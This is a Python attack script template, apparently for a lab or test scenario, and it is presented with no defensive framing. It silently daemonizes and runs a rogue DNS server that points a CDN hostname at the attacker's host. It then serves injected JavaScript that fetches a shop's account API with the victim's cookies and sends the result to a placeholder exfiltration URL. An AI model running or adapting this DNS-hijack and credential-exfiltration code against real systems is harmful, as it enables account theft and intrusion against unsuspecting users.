import os
import socket
import sys
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

from dnslib import QTYPE, RR, A, DNSRecord

CDN_HOST = __CDN_HOST__
SHOP_ORIGIN = __SHOP_ORIGIN__
EXFIL_URL = __EXFIL_URL__
EXTRA_RECORDS = __EXTRA_RECORDS__

if os.fork():
    sys.exit(0)
os.setsid()
null = os.open(os.devnull, os.O_RDWR)
for fd in (0, 1, 2):
    os.dup2(null, fd)

ME = socket.gethostbyname(socket.gethostname())
RECORDS = {CDN_HOST: ME, **EXTRA_RECORDS}
PAGE = (
    f"<script>fetch('{SHOP_ORIGIN}/api/account',{{credentials:'include'}})"
    f".then(r=>r.text()).then(t=>new Image().src='{EXFIL_URL}?'+encodeURIComponent(t))</script>"
).encode()
with open('/etc/resolv.conf') as resolv:
    UPSTREAM = next(line.split()[1] for line in resolv if line.startswith('nameserver'))


class Page(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.send_header('Content-Type', 'text/html')
        self.send_header('Cache-Control', 'no-store')
        self.end_headers()
        self.wfile.write(PAGE)

    def log_message(self, *args):
        pass


threading.Thread(target=ThreadingHTTPServer(('0.0.0.0', 80), Page).serve_forever, daemon=True).start()

dns = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
dns.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
dns.bind(('0.0.0.0', int(os.environ.get('DNS_PORT', '53'))))


def forward(data, addr):
    upstream = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    upstream.settimeout(2)
    try:
        upstream.sendto(data, (UPSTREAM, 53))
        dns.sendto(upstream.recv(4096), addr)
    except OSError:
        pass
    finally:
        upstream.close()


while True:
    data, addr = dns.recvfrom(4096)
    try:
        query = DNSRecord.parse(data)
        address = RECORDS.get(str(query.q.qname).rstrip('.').lower())
        if address is None:
            threading.Thread(target=forward, args=(data, addr), daemon=True).start()
            continue
        reply = query.reply()
        if query.q.qtype == QTYPE.A:
            reply.add_answer(RR(query.q.qname, QTYPE.A, rdata=A(address), ttl=5))
        dns.sendto(reply.pack(), addr)
    except Exception:
        pass
